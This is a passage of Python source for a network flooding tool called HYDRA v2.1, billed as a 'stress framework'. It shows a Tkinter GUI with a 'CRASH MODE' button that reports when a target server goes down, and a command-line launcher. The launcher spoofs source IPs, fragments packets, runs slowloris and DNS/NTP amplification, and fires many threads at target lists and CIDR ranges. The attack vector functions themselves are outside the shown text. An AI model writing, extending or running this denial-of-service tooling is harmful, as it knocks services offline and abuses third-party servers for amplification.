                             command=self._do_stop, state="disabled", **btn)
        self.bsp.pack(side="left", padx=(0,6))

        self.bc = tk.Button(br, text="☠  CRASH MODE", bg="#8b0000", fg="#ff4444",
                            activebackground="#ff0000", activeforeground=WHITE,
                            command=self._crash, **btn)
        self.bc.pack(side="left", padx=(0,6))

        tk.Button(br, text="CLEAR OUTPUT", bg=BG3, fg=GREY,
                  activebackground=BORDER, activeforeground=WHITE,
                  command=self._clr, **btn).pack(side="right")

        self._b_pulse = tk.Button(br, text="● IDLE", bg="#1a0000", fg="#660000",
                                  state="disabled", font=self.fm, relief="flat",
                                  bd=0, padx=14, pady=9)
        self._b_pulse.pack(side="right", padx=(0,10))

        self.root.bind("<Control-d>", lambda e: self._crash())
        self.root.bind("<Control-D>", lambda e: self._crash())

    # ── LOG ───────────────────────────────────────────────────────────────────
    def _build_log(self):
        tk.Frame(self.root, bg=BORDER, height=1).pack(fill="x")
        lh = tk.Frame(self.root, bg=BG2, pady=4, padx=14)
        lh.pack(fill="x")
        tk.Label(lh, text="LIVE OUTPUT", bg=BG2, fg=GREY, font=self.fsc).pack(side="left")

        lf = tk.Frame(self.root, bg=BG)
        lf.pack(fill="both", expand=True)

        self.log = tk.Text(lf, bg=BG, fg=CYAN, font=self.fm,
                           insertbackground=WHITE, selectbackground=BORDER,
                           relief="flat", bd=0, padx=14, pady=6,
                           state="disabled", wrap="none")
        sb_v = tk.Scrollbar(lf, orient="vertical",   command=self.log.yview,
                            bg=BG2, troughcolor=BG, activebackground=BORDER)
        sb_h = tk.Scrollbar(lf, orient="horizontal", command=self.log.xview,
                            bg=BG2, troughcolor=BG, activebackground=BORDER)
        self.log.configure(yscrollcommand=sb_v.set, xscrollcommand=sb_h.set)
        sb_v.pack(side="right",  fill="y")
        sb_h.pack(side="bottom", fill="x")
        self.log.pack(side="left", fill="both", expand=True)

        for tag, col in zip(
            ["h","r","r2","o","y","gr","p","b","pk","w","c","g","g2"],
            [RED_BRIGHT, RED, RED_BRIGHT, ORANGE, YELLOW, GREY, PURPLE, BLUE, PINK, WHITE, CYAN, GREEN, GREEN_BRIGHT],
        ):
            self.log.tag_configure(tag, foreground=col)

    _TAG = {
        CYAN:"c", GREEN:"g", GREEN_BRIGHT:"g2", RED:"r", RED_BRIGHT:"r2",
        ORANGE:"o", YELLOW:"y", GREY:"gr", PURPLE:"p", BLUE:"b", PINK:"pk", WHITE:"w",
        "h":"h","c":"c","g":"g","g2":"g2","r":"r","r2":"r2","o":"o",
        "y":"y","gr":"gr","p":"p","b":"b","pk":"pk","w":"w",
    }

    def _ll(self, msg, tag="c"):
        t = self._TAG.get(tag, "c")
        self.log.config(state="normal")
        self.log.insert("end", msg + "\n", t)
        self.log.see("end")
        self.log.config(state="disabled")

    def _clr(self):
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")

    # ── ACTIONS ───────────────────────────────────────────────────────────────
    def _start(self): self._go(crash=False)
    def _crash(self): self._go(crash=True)

    def _go(self, crash=False):
        if self.running:
            return

        ip = self.v_ip.get().strip()
        try: port = int(self.v_port.get())
        except: self._ll("[!] invalid port", "r2"); return
        try: threads_n = int(self.v_threads.get())
        except: threads_n = 32
        try: rate = int(self.v_rate.get())
        except: rate = 100_000
        try: dur = int(self.v_dur.get())
        except: dur = 0
        try: psize = int(self.v_size.get())
        except: psize = 1024
        try: burst = int(self.v_burst.get())
        except: burst = 0
        try: bursti = float(self.v_bursti.get())
        except: bursti = 0.5
        try: sl = int(self.v_slconns.get())
        except: sl = 500
        try: tlsp = int(self.v_tlsp.get())
        except: tlsp = 443

        pr = self.v_prange.get().strip()
        if pr:
            try:
                lo, hi = pr.split("-")
                CFG.port_range = (int(lo), int(hi))
            except Exception:
                CFG.port_range = (1, 65535)

        if not ip:
            self._ll("[!] enter a target IP", "r2"); return
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            try:
                ip = socket.gethostbyname(ip)
            except Exception:
                self._ll(f"[!] cannot resolve {ip}", "r2"); return

        mode = self._sel_mode
        self.running    = True
        self.crash_mode = crash
        self._dur = dur; self._t0 = time.monotonic()

        mc    = MODE_COLORS.get(mode, WHITE)
        label = "☠ CRASHING" if crash else f"⚡ {mode.upper()}"
        self.bst.config(state="disabled", bg="#1a3a1a")
        self.bc.config(state="disabled", bg="#3a0000", fg="#660000",
                       text="☠  RUNNING..." if crash else "☠  CRASH MODE")
        self.bsp.config(state="normal", bg=RED, fg=WHITE)
        self._b_pulse.config(bg="#8b0000", fg="#ff4444", text=label)
        self.pb.config(bg=PURPLE if crash else mc)
        self._status_lbl.config(text="● RUNNING", fg=GREEN_BRIGHT)
        self._s_status.config(text=("CRASH!" if crash else mode.upper()), fg=mc)

        # FIX: clear and reset the shared stop event
        _gui_stop.clear()

        self._ll("="*60, "pk" if crash else "c")
        self._ll(
            f"  {'☠ CRASH MODE' if crash else '▶ START'}  |  {ip}:{port}  |  MODE: {mode.upper()}",
            "pk" if crash else "c"
        )
        self._ll(
            f"  threads:{threads_n}  rate:{rate:,}pps  dur:{dur or '∞'}s"
            f"  size:{psize}B  burst:{burst}",
            "gr"
        )
        self._ll("="*60, "pk" if crash else "c")

        def on_tick(el, sent, drops, pps, mbps, peak):
            self.root.after(0, lambda: self._upd(el, sent, drops, pps, mbps))

        def on_done():
            self.root.after(0, self._fin)

        def on_crash(el, sent, byt):
            self.root.after(0, lambda: (
                self._s_status.config(text="CRASHED!", fg=RED_BRIGHT),
                self.pb.config(bg=RED_BRIGHT),
                self._ll(f"  ☠  SERVER DOWN at {el:.1f}s  |  sent: {sent:,}", "r2")
            ))

        global _gui_session_thread
        _gui_session_thread = threading.Thread(
            target=_gui_run_session,
            args=(ip, port, threads_n, rate, dur, psize, mode,
                  self.v_spoof.get(), self.v_rttl.get(), self.v_rport.get(),
                  self.v_frag.get(), burst, bursti,
                  self.v_hhost.get().strip(), self.v_hpath.get().strip() or "/",
                  tlsp, sl,
                  self.v_ampsrv.get().strip(), self.v_dnsres.get().strip(),
                  self.v_ntpsrv.get().strip(), crash,
                  on_tick, on_done, on_crash),
            daemon=True
        )
        _gui_session_thread.start()
        self._prog()

    def _do_stop(self):
        _gui_stop.set()
        self._ll("[*] stop signal sent.", "y")

    def _upd(self, el, sent, drops, pps, mbps):
        self._s_sent.config(text=f"{sent:,}")
        self._s_drops.config(text=f"{drops:,}")
        self._s_pps.config(text=f"{pps:,.0f}")
        self._s_mbps.config(text=f"{mbps:.3f} Mbps")
        self._s_elapsed.config(text=f"{el:.1f}s")

    def _fin(self):
        self.running = False
        # FIX: cancel pending progress loop before resetting
        if self._prog_id is not None:
            self.root.after_cancel(self._prog_id)
            self._prog_id = None

        self.bst.config(state="normal", bg=GREEN, fg=WHITE)
        self.bc.config(state="normal", bg="#8b0000", fg="#ff4444", text="☠  CRASH MODE")
        self.bsp.config(state="disabled", bg="#5a1a1a", fg="#888")
        self._status_lbl.config(text="● DONE", fg=YELLOW)
        self._b_pulse.config(text="● IDLE")
        cur = self._s_status.cget("text")
        if cur not in ("CRASHED!",):
            self._s_status.config(text="DONE", fg=YELLOW)
        self.pb.place(relwidth=1)
        self._ll("─"*60, "gr")
        self._ll("  SESSION COMPLETE", "g2")
        self._ll("─"*60, "gr")
        self._pulse()

    # FIX: store after-id; don't reschedule after session ends
    def _prog(self):
        if not self.running:
            self._prog_id = None
            return
        if self.crash_mode:
            with STATS._lock:
                s = STATS.total_pkts
            self.pb.place(relwidth=(s % 50000) / 50000)
            self.pb.config(bg=PURPLE)
        elif self._dur > 0:
            f  = min((time.monotonic() - self._t0) / max(self._dur, 1), 1.0)
            mc = MODE_COLORS.get(self._sel_mode, GREEN)
            self.pb.place(relwidth=f)
            self.pb.config(bg=mc)
        else:
            cycle = (time.monotonic() * 0.4) % 1.0
            self.pb.place(relwidth=0.3, relx=max(0, min(0.7, cycle - 0.15)))

        self._prog_id = self.root.after(100, self._prog)

    def _pulse(self):
        if self.running:
            return
        self._pulse_p = not self._pulse_p
        try:
            self._b_pulse.config(
                bg="#ff0000" if self._pulse_p else "#3a0000",
                fg="#ffffff" if self._pulse_p else "#660000"
            )
        except Exception:
            pass
        self.root.after(600, self._pulse)

    def _poll(self):
        try:
            while True:
                msg, col = _gui_log_q.get_nowait()
                self._ll(msg, self._TAG.get(col, "c"))
        except queue.Empty:
            pass
        self.root.after(50, self._poll)


def run_gui():
    root = tk.Tk()
    app  = HydraApp(root)
    root.protocol("WM_DELETE_WINDOW", lambda: (
        _gui_stop.set(), root.destroy(), os._exit(0)
    ))
    root.mainloop()

# ═══════════════════════════════════════════════════════════════════
#  CLI MAIN
# ═══════════════════════════════════════════════════════════════════

def _parse_args():
    p = argparse.ArgumentParser(
        prog="hydra2",
        description="HYDRA v2.1 — APEX Network Stress Framework",
        formatter_class=argparse.RawTextHelpFormatter
    )
    p.add_argument("--gui", action="store_true", help="Launch GUI")
    g = p.add_argument_group("targeting")
    g.add_argument("-t", "--targets",    default="targets.txt")
    g.add_argument("-p", "--port",       type=int, default=80)
    g.add_argument("--port-range",       default="1-65535")
    g.add_argument("--no-rand-port",     action="store_true")
    g.add_argument("--cidr-limit",       type=int, default=0,
                   help="Max hosts to load per CIDR range (0=unlimited)")
    g = p.add_argument_group("rate")
    g.add_argument("-r", "--rate",       type=int, default=100_000)
    g.add_argument("-T", "--threads",    type=int, default=32)
    g.add_argument("--burst",            type=int, default=0)
    g.add_argument("--burst-interval",   type=float, default=0.5)
    g.add_argument("-d", "--duration",   type=int, default=0)
    g = p.add_argument_group("crafting")
    g.add_argument("-m", "--mode",       default="both", choices=list(MODES.keys()))
    g.add_argument("-s", "--size",       type=int, default=1024)
    g.add_argument("--no-spoof",         action="store_true")
    g.add_argument("--no-rand-ttl",      action="store_true")
    g.add_argument("--fragment",         action="store_true")
    g.add_argument("--frag-size",        type=int, default=8)
    g.add_argument("--tcp-window",       type=int, default=65535)
    g.add_argument("--tcp-mss",          type=int, default=1460)
    g = p.add_argument_group("L7")
    g.add_argument("--http-host",        default="")
    g.add_argument("--http-path",        default="/")
    g.add_argument("--http-method",      default="GET")
    g.add_argument("--tls-port",         type=int, default=443)
    g.add_argument("--slowloris-conns",  type=int, default=500)
    g = p.add_argument_group("amplification")
    g.add_argument("--amp-servers",      default="")
    g.add_argument("--dns-resolvers",    default="")
    g.add_argument("--ntp-servers",      default="")
    g = p.add_argument_group("output")
    g.add_argument("--stats-interval",   type=float, default=1.0)
    g.add_argument("--output-json",      default="")
    g.add_argument("--max-errors",       type=int, default=50_000)
    g.add_argument("--send-buf",         type=int, default=2**23)
    g.add_argument("-v", "--verbose",    action="store_true")
    return p.parse_args()


def main():
    args = _parse_args()

    if args.gui or len(sys.argv) == 1:
        run_gui()
        return

    CFG.port            = args.port
    CFG.rate            = args.rate
    CFG.threads         = args.threads
    CFG.mode            = args.mode
    CFG.payload_size    = args.size
    CFG.duration        = args.duration
    CFG.burst           = args.burst
    CFG.burst_interval  = args.burst_interval
    CFG.spoof_src       = not args.no_spoof
    CFG.randomize_port  = not args.no_rand_port
    CFG.randomize_ttl   = not args.no_rand_ttl
    CFG.fragment        = args.fragment
    CFG.frag_size       = args.frag_size
    CFG.tcp_window      = args.tcp_window
    CFG.tcp_mss         = args.tcp_mss
    CFG.stats_interval  = args.stats_interval
    CFG.output_json     = args.output_json
    CFG.max_errors      = args.max_errors
    CFG.send_buf        = args.send_buf
    CFG.verbose         = args.verbose
    CFG.http_host       = args.http_host
    CFG.http_path       = args.http_path
    CFG.http_method     = args.http_method
    CFG.tls_port        = args.tls_port
    CFG.slowloris_conns = args.slowloris_conns

    if args.port_range:
        lo, hi = args.port_range.split("-")
        CFG.port_range = (int(lo), int(hi))
    if args.amp_servers:   CFG.amp_servers   = [s.strip() for s in args.amp_servers.split(",")]
    if args.dns_resolvers: CFG.dns_resolvers = [s.strip() for s in args.dns_resolvers.split(",")]
    if args.ntp_servers:   CFG.ntp_servers   = [s.strip() for s in args.ntp_servers.split(",")]

    cidr_limit = args.cidr_limit if args.cidr_limit > 0 else None
    targets    = load_targets(args.targets, cidr_limit=cidr_limit)
    if not targets:
        LOG.error("no targets"); sys.exit(1)

    funcs   = MODES[CFG.mode]
    vectors = len(funcs)
    workers = CFG.threads * len(targets) * vectors + 1

    print(BANNER)
    print(f"\033[90m  targets  :\033[0m \033[1m{targets}\033[0m")
    print(f"\033[90m  port     :\033[0m \033[1m{CFG.port}\033[0m")
    print(f"\033[90m  mode     :\033[0m \033[1m{CFG.mode}\033[0m  ({vectors} vector(s))")
    print(f"\033[90m  threads  :\033[0m \033[1m{CFG.threads} × {len(targets)} × {vectors} = {workers-1} workers\033[0m")
    print(f"\033[90m  rate     :\033[0m \033[1m{CFG.rate:,} pps/thread\033[0m")
    print(f"\033[90m  spoof    :\033[0m \033[1m{CFG.spoof_src}\033[0m")
    print(f"\033[90m  duration :\033[0m \033[1m{'∞' if not CFG.duration else str(CFG.duration)+'s'}\033[0m")
    print(f"\033[90m  burst    :\033[0m \033[1m{CFG.burst or 'off'}\033[0m\n")

    stop = threading.Event()

    def _sig(sig, _):
        print("\n\033[91m[*] signal — shutting down...\033[0m")
        stop.set()

    signal.signal(signal.SIGINT,  _sig)
    signal.signal(signal.SIGTERM, _sig)

    with ThreadPoolExecutor(max_workers=workers) as pool:
        pool.submit(_stats_thread, stop)
        for ip in targets:
            for fn in funcs:
                for _ in range(CFG.threads):
                    pool.submit(fn, ip, stop)
        while not stop.is_set():
            time.sleep(0.25)

    STATS.tick()
    print(STATS.report())
    if CFG.output_json:
        with open(CFG.output_json, "w") as f:
            json.dump(STATS.to_dict(), f, indent=2)
        print(f"[*] stats → {CFG.output_json}")
    print("\033[92m[*] done\033[0m")


if __name__ == "__main__":
    main()